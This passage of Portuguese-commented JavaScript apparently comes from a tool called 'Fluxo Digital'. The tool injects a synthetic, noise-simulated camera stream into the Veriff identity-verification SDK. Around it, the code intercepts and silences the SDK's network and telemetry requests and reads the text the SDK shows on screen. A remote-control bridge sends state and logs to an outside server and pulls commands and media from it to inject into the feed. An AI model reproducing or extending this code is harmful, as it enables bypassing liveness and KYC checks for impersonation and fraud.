      vistos: new Set(),
      iniciar() {
        this.ativo = true;
        if (leitorTelaTimer) return;
        leitorTelaTimer = setInterval(() => this.ler(), 1500);
        log('👁 leitor de tela do SDK ativado (lendo o que a Veriff exibe).');
      },
      parar() {
        this.ativo = false;
        if (leitorTelaTimer) { clearInterval(leitorTelaTimer); leitorTelaTimer = null; }
        this.vistos = new Set();
        log('👁 leitor de tela do SDK desativado.');
      },
      ler() {
        try {
          const agora = new Set();
          const raizes = raizesComSombra(doc);
          for (let r = 0; r < raizes.length; r++) {
            let folhas = null;
            try { folhas = raizes[r].querySelectorAll ? raizes[r].querySelectorAll('h1,h2,h3,h4,h5,strong,b,span,p,button,label,[role=alert],[role=status],[role=heading]') : null; } catch (e) { folhas = null; }
            if (!folhas) continue;
            for (let i = 0; i < folhas.length; i++) {
              const el = folhas[i];
              if (el.closest && el.closest('[data-fd-own]')) continue;
              if (el.childElementCount) continue;
              const t = (el.textContent || '').replace(/\s+/g, ' ').trim();
              if (!t || t.length > 90) continue;
              const rct = el.getBoundingClientRect();
              if (!(rct.width && rct.height)) continue;
              agora.add(t);
            }
          }
          const novidades = [];
          agora.forEach((t) => { if (!this.vistos.has(t)) novidades.push(t); });
          this.vistos = agora;
          if (novidades.length) {
            log('👁 SDK na tela: ' + novidades.slice(0, 8).join(' | '));
          }
        } catch (e) {}
      }
    };
    q('[data-fd-logs-completos]').addEventListener('change', (e) => {
      logsCompletos = e.target.checked;
      renderLog(q('[data-fd-log]'));
    });
    q('[data-fd-ler-tela]').addEventListener('change', (e) => {
      if (e.target.checked) leitorTela.iniciar();
      else leitorTela.parar();
    });

    q('[data-fd-colapsar]').addEventListener('click', (e) => {
      const colapsado = painel.raiz.classList.toggle('colapsado');
      e.target.textContent = colapsado ? '+' : '—';
      hudSuspenso = colapsado;
    });

    /* ── navegação por abas (persistida no storage) ── */
    const FD_CHAVE = 'fluxo-digital.painel.v3';
    const lerPrefs = () => { try { return JSON.parse(global.localStorage.getItem(FD_CHAVE) || '{}') || {}; } catch (e) { return {}; } };
    const gravarPrefs = (p) => { try { global.localStorage.setItem(FD_CHAVE, JSON.stringify(p)); } catch (e) {} };
    const prefs = lerPrefs();

    const abas = painel.raiz.querySelectorAll('.fd-aba[data-fd-aba]');
    const paineis = painel.raiz.querySelectorAll('.fd-tab[data-fd-tab]');
    const ativarAba = (nome) => {
      abas.forEach((a) => a.classList.toggle('ativa', a.getAttribute('data-fd-aba') === nome));
      paineis.forEach((t) => { if (t.getAttribute('data-fd-tab') === nome) t.removeAttribute('hidden'); else t.setAttribute('hidden', ''); });
    };
    abas.forEach((a) => {
      a.addEventListener('click', () => {
        const nome = a.getAttribute('data-fd-aba');
        ativarAba(nome);
        const p = lerPrefs(); p.aba = nome; gravarPrefs(p);
      });
    });
    ativarAba(prefs.aba || 'principal');

    /* arrastar pelo cabeçalho (mouse/touch) — com trava de viewport p/ não sumir da tela */
    (function () {
      const cab = q('[data-fd-head]');
      const raiz = painel.raiz;
      let arrastando = false, dx = 0, dy = 0, pid = null;

      const mover = (cx, cy) => {
        const vw = global.innerWidth || doc.documentElement.clientWidth || 800;
        const vh = global.innerHeight || doc.documentElement.clientHeight || 600;
        const w = raiz.offsetWidth || 240;
        // garante que um trecho do cabeçalho fique sempre visível (nunca fica preso fora)
        const left = clamp(cx - dx, 40 - w, vw - 40);
        const top = clamp(cy - dy, 0, vh - 44);
        raiz.style.left = left + 'px';
        raiz.style.top = top + 'px';
        raiz.style.right = 'auto';
        raiz.style.bottom = 'auto';
      };

      const fim = () => {
        arrastando = false;
        cab.style.cursor = 'grab';
        if (pid != null) { try { cab.releasePointerCapture(pid); } catch (er) {} pid = null; }
      };

      cab.addEventListener('pointerdown', (e) => {
        if (e.target && e.target.closest && e.target.closest('button')) return;
        arrastando = true;
        pid = e.pointerId;
        const r = raiz.getBoundingClientRect();
        dx = e.clientX - r.left; dy = e.clientY - r.top;
        cab.style.cursor = 'grabbing';
        try { cab.setPointerCapture(e.pointerId); } catch (er) {}
        e.preventDefault();
      });
      cab.addEventListener('pointermove', (e) => {
        if (!arrastando) return;
        mover(e.clientX, e.clientY);
      });
      cab.addEventListener('pointerup', fim);
      cab.addEventListener('pointercancel', fim);
      cab.addEventListener('lostpointercapture', fim);
    })();

    /* atalhos globais */
    doc.addEventListener('keydown', (e) => {
      const tag = (e.target && e.target.tagName) || '';
      if (/^(INPUT|TEXTAREA|SELECT)$/.test(tag)) return;
      const passo = e.shiftKey ? 0.18 : 0.06;
      if (e.key === 'ArrowLeft') { js.definir(motor.panX - passo, motor.panY); e.preventDefault(); }
      else if (e.key === 'ArrowRight') { js.definir(motor.panX + passo, motor.panY); e.preventDefault(); }
      else if (e.key === 'ArrowUp') { js.definir(motor.panX, motor.panY - passo); e.preventDefault(); }
      else if (e.key === 'ArrowDown') { js.definir(motor.panX, motor.panY + passo); e.preventDefault(); }
      else if (e.key === '+' || e.key === '=') { aplicarZoom(motor.zoom + 0.1); e.preventDefault(); }
      else if (e.key === '-' || e.key === '_') { aplicarZoom(motor.zoom - 0.1); e.preventDefault(); }
      else if (e.key === '0') { js.centro(); aplicarZoom(1); }
      else if (e.key === 'Enter' && (e.metaKey || e.ctrlKey)) { enviar(); e.preventDefault(); }
    });

    /* o pré-visualizador recebe o MESMO stream do SDK */
    Stream.anexar(q('[data-fd-preview]'));

    Injetor.iniciar();
    Injetor.observer = Injetor.observadorPrincipal;

    /* ── laço de render + bomba de reserva com a aba oculta ── */
    let bomba = null;
    function laco() {
      try { motor.desenhar(); } catch (e) { /* um quadro falho não pode matar o stream */ }
      pedido = global.requestAnimationFrame ? requestAnimationFrame(laco) : setTimeout(laco, 1000 / CONFIG.fps);
    }
    let pedido = requestAnimationFrame(laco);

    doc.addEventListener('visibilitychange', () => {
      hudSuspenso = doc.hidden || painel.raiz.classList.contains('colapsado');
      if (doc.hidden && !bomba) {
        /* rAF morre em segundo plano: sem isto o stream congela e o SDK
           lê o mesmo quadro uma vez após a outra */
        bomba = setInterval(() => { motor.desenhar(); }, Math.max(33, 1000 / Math.min(CONFIG.fps, 15)));
      } else if (!doc.hidden && bomba) {
        clearInterval(bomba); bomba = null;
        motor.ultimoT = agoraMs();
      }
    });

    /* ── API pública ── */
    const FD = (global.FluxoDigital = global.FluxoDigital || {});
    FD.version = FD_VERSION;
    FD.config = CONFIG;
    FD.padrao = PADRAO;
    FD.motor = motor;
    FD._motor = motor;
    FD.stream = Stream.stream;
    FD.trilha = Stream.trilha;
    try { Object.defineProperty(FD, 'stream', { get: function () { return Stream.stream; }, configurable: true }); } catch (e) {}
    try { Object.defineProperty(FD, 'trilha', { get: function () { return Stream.trilha; }, configurable: true }); } catch (e) {}
    FD.regras = REGRAS;
    FD.rede = Rede;
    FD.testarRegra = (url, metodo) => Rede.testar(url, metodo);
    FD.diagnostico = DiagnosticoPro;
    FD.etapa = FluxoEstado;
    FD.injetor = Injetor;
    FD.joystick = js;
    FD.painel = painel.raiz;
    FD.media = (m) => usarArquivo(m && m.length ? m[0] : m);
    FD.enviar = enviar;
    FD.capturar = capturar;
    FD.zoom = aplicarZoom;
    FD.enquadrar = (x, y, z) => { js.definir(x, y); if (z != null) aplicarZoom(z); };
    FD.ultimoQuadro = () => ultimoBlob;
    FD.modo = (novo) => {
      if (novo == null) return CONFIG.modoObservacao ? 'observacao' : 'ativo';
      definirModo(novo);
      return CONFIG.modoObservacao ? 'observacao' : 'ativo';
    };
    FD._log = (linha) => {
      try { if (global.console && global.console.log) global.console.log('[Fluxo Digital 🔥]', linha); } catch (e) {}
      const d = new Date();
      const h = String(d.getHours()).padStart(2, '0') + ':' + String(d.getMinutes()).padStart(2, '0') +
                ':' + String(d.getSeconds()).padStart(2, '0');
      filaLog.push(h + '  ' + linha);
      if (!logAgendado) { logAgendado = true; requestAnimationFrame(flushLog); }
    };
    FD.estado = () => ({
      fps: Math.round(motor.fps),
      quadros: motor.frame,
      delta: motor.delta,
      sigma: motor.sigma,
      tremorPx: motor.oscilador.amplitude,
      alphaExposicao: motor.oscilador.alpha,
      grao: CONFIG.grain,
      midia: motor.fonte ? {
        tipo: motor.fonte.tipo, nome: motor.fonte.nome,
        largura: motor.fonte.largura, altura: motor.fonte.altura
      } : null,
      sensor: motor.sensor.width + '×' + motor.sensor.height,
      stream: Stream.stream ? Stream.stream.id : null,
      trilha: Stream.trilha ? Stream.trilha.readyState : null,
      rtcPeerConnection: false,
      alvoSDK: Injetor.ultimoAlvo
        ? (Injetor.ultimoAlvo.id || Injetor.ultimoAlvo.getAttribute('data-testid') || 'video') : null,
      interceptados: Rede.interceptados,
      passagens: Rede.passagens,
      zoom: motor.zoom,
      pan: [motor.panX, motor.panY]
    });

    /* ── ponte remota: envia estado e aplica comandos do painel do PC ── */
    if (modoRemoto) {
      let ultimoComandoId = 0;
      const thumbnailRemoto = () => {
        try {
          const s = motor.saida;
          if (!s || !s.width) return null;
          const maxDim = 200;
          const k = Math.min(1, maxDim / Math.max(s.width, s.height));
          const tw = Math.max(2, Math.round(s.width * k));
          const th = Math.max(2, Math.round(s.height * k));
          const c = doc.createElement('canvas');
          c.width = tw; c.height = th;
          c.getContext('2d').drawImage(s, 0, 0, tw, th);
          return c.toDataURL('image/jpeg', 0.55);
        } catch (e) { return null; }
      };
      const snapshotRemoto = () => ({
        versao: FD_VERSION, modeloCamera: CONFIG.modeloCamera, ts: Date.now(),
        modo: CONFIG.modoObservacao ? 'observacao' : 'ativo',
        etapa: FluxoEstado.etapa, detalhe: FluxoEstado.detalhe,
        etapaHaMs: Date.now() - FluxoEstado.marcado,
        pendentes: Rede.registros.filter((r) => r.estado === 'pendente').slice(-6).map((r) => r.metodo + ' ' + (r.rota || r.url)),
        sdkCarregando: sdkCarregando,
        painelOculto: painel.raiz.classList.contains('fd-oculto'),
        metrics: {
          fps: Math.round(motor.fps), quadros: motor.frame,
          delta: motor.delta, sigma: motor.sigma,
          zoom: motor.zoom, pan: [motor.panX, motor.panY],
          rotacao: motor.rotacao, resolucao: CONFIG.largura + 'x' + CONFIG.altura
        },
        midia: motor.fonte ? { nome: motor.fonte.nome, tipo: motor.fonte.tipo, largura: motor.fonte.largura, altura: motor.fonte.altura } : null,
        alvoSDK: Injetor.ultimoAlvo ? (Injetor.ultimoAlvo.id || Injetor.ultimoAlvo.getAttribute('data-testid') || 'video') : null,
        redeResumo: { interceptados: Rede.interceptados, passagens: Rede.passagens, telemetrias: Rede.silenciosos },
        rede: Rede.registros.slice(-120),
        eventos: DiagnosticoPro.eventos.slice(-120),
        thumbnail: thumbnailRemoto(),
        logs: historicoLog.slice(-400)
      });
      const postarEstado = () => {
        if (!fetchReal) return;
        try {
          fetchReal(remotoBase + '/fluxo-digital/remoto/estado?token=' + encodeURIComponent(remotoToken), {
            method: 'POST', headers: { 'content-type': 'application/json' },
            body: JSON.stringify(snapshotRemoto())
          }).catch(function () {});
        } catch (e) {}
      };
      const injetarMidiaRemota = (c) => {
        if (!fetchReal) return;
        /* injetar mídia pelo PC implica operar em modo ativo */
        if (CONFIG.modoObservacao) definirModo('ativo');
        const id = String(c.id || '');
        const nome = String(c.nome || 'midia-remota');
        const tipo = String(c.tipo || 'application/octet-stream');
        if (!id) { log('⚠ comando de mídia sem id — ignorado.'); return; }
        log('📥 mídia recebida do gerenciador — baixando (' + nome + ')…');
        fetchReal(remotoBase + '/fluxo-digital/remoto/midia?id=' + encodeURIComponent(id) + '&token=' + encodeURIComponent(remotoToken), { method: 'GET' })
          .then(function (r) {
            if (!r || !r.ok) throw new Error('download falhou (status ' + (r && r.status) + ')');
            return r.blob();
          })
          .then(function (b) {
            const f = new File([b], nome, { type: tipo || b.type || 'application/octet-stream' });
            return usarArquivo(f);
          })
          .catch(function (er) {
            log('❌ injeção de mídia remota falhou: ' + ((er && er.message) || er));
            DiagnosticoPro.erro('remoto', 'falha ao injetar mídia remota', { mensagem: (er && er.message) || String(er) });
          });
      };
      const aplicarComando = (c) => {
        if (!c || !c.acao) return;
        try {
          if (c.acao === 'zoom') aplicarZoom(parseFloat(c.valor));
          else if (c.acao === 'pan') js.definir(clamp(parseFloat(c.x) || 0, -1, 1), clamp(parseFloat(c.y) || 0, -1, 1));
          else if (c.acao === 'rotacao') motor.rotacao = (parseInt(c.valor, 10) || 0) % 360;
          else if (c.acao === 'perfil') { const p = String(c.valor).split('x'); aplicarResolucao(parseInt(p[0], 10), parseInt(p[1], 10)); }
          else if (c.acao === 'enviar') enviar().catch(function () {});
          else if (c.acao === 'mostrarPainel') mostrarPainel();
          else if (c.acao === 'ocultarPainel') ocultarPainel();
          else if (c.acao === 'modo') definirModo(c.valor);
          else if (c.acao === 'midia') injetarMidiaRemota(c);
        } catch (e) { DiagnosticoPro.aviso('remoto', 'falha ao aplicar comando remoto', { acao: c.acao, mensagem: e.message }); }
      };
      const buscarComandos = () => {
        if (!fetchReal) return;
        fetchReal(remotoBase + '/fluxo-digital/remoto/comandos?token=' + encodeURIComponent(remotoToken) + '&desde=' + ultimoComandoId, { method: 'GET' })
          .then(function (r) { return r.json ? r.json() : r; })
          .then(function (d) {
            const cmds = (d && d.comandos) || [];
            for (let i = 0; i < cmds.length; i++) {
              ultimoComandoId = Math.max(ultimoComandoId, cmds[i].id || 0);
              aplicarComando(cmds[i]);
            }
          })
          .catch(function () {});
      };
      setInterval(postarEstado, 1000);
      setInterval(buscarComandos, 700);
      postarEstado();
      buscarComandos();
      FD.remoto = { ativo: true, base: remotoBase, snapshot: snapshotRemoto };
      log('🌐 modo remoto ativo → ' + remotoBase);
    }

    FD._log('Fluxo Digital v' + FD.version + ' no ar · modo ' + (CONFIG.modoObservacao ? 'observação' : 'ativo') +
            ' · captureStream(' + CONFIG.fps + ') · 0 RTCPeerConnection.');
    aplicarZoom(1);
    hud();
    FD._iniciado = true;
    DiagnosticoPro.sucesso('boot', 'painel iniciado com sucesso (v' + FD_VERSION + ' · modo ' + (CONFIG.modoObservacao ? 'observação' : 'ativo') + ').', { userAgent: (global.navigator && global.navigator.userAgent) || null, modo: CONFIG.modoObservacao ? 'observacao' : 'ativo' });
    return FD;
  }

  if (typeof document !== 'undefined') {
    const iniciar = function () {
      try { boot(); }
      catch (e) {
        DiagnosticoPro.critico('boot', 'falha na inicialização do painel', { mensagem: e && e.message, stack: e && e.stack });
        try { if (global.console && console.error) console.error('[Fluxo Digital 🔥] boot falhou:', e); } catch (e2) {}
      }
    };
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', iniciar, { once: true });
    } else {
      setTimeout(iniciar, 0);
    }
  }

  /* ── captura global de erros e promessas rejeitadas (DiagnosticoPro) ── */
  if (typeof window !== 'undefined' && window.addEventListener) {
    window.addEventListener('error', function (e) {
      try {
        DiagnosticoPro.erro('js', e.message || 'erro de script', {
          arquivo: e.filename || null, linha: e.lineno, coluna: e.colno,
          stack: (e.error && e.error.stack) || null
        });
      } catch (_) {}
    });
    window.addEventListener('unhandledrejection', function (e) {
      try {
        const r = e.reason;
        DiagnosticoPro.erro('promessa', (r && r.message) || 'promessa rejeitada sem mensagem', {
          stack: (r && r.stack) || null
        });
      } catch (_) {}
    });
  }

  /* exports para teste fora do navegador */
  if (typeof module !== 'undefined' && module.exports) {
    module.exports = {
      PADRAO, CONFIG, clamp, lerp, criarRng, gerarCampoRuido, criarTileRuido,
      OsciladorVivo, MotorCMOS, REGRAS, Rede, Stream, Injetor, criarResposta,
      DiagnosticoPro, FluxoEstado
    };
  }
})(typeof globalThis !== 'undefined' ? globalThis : this);
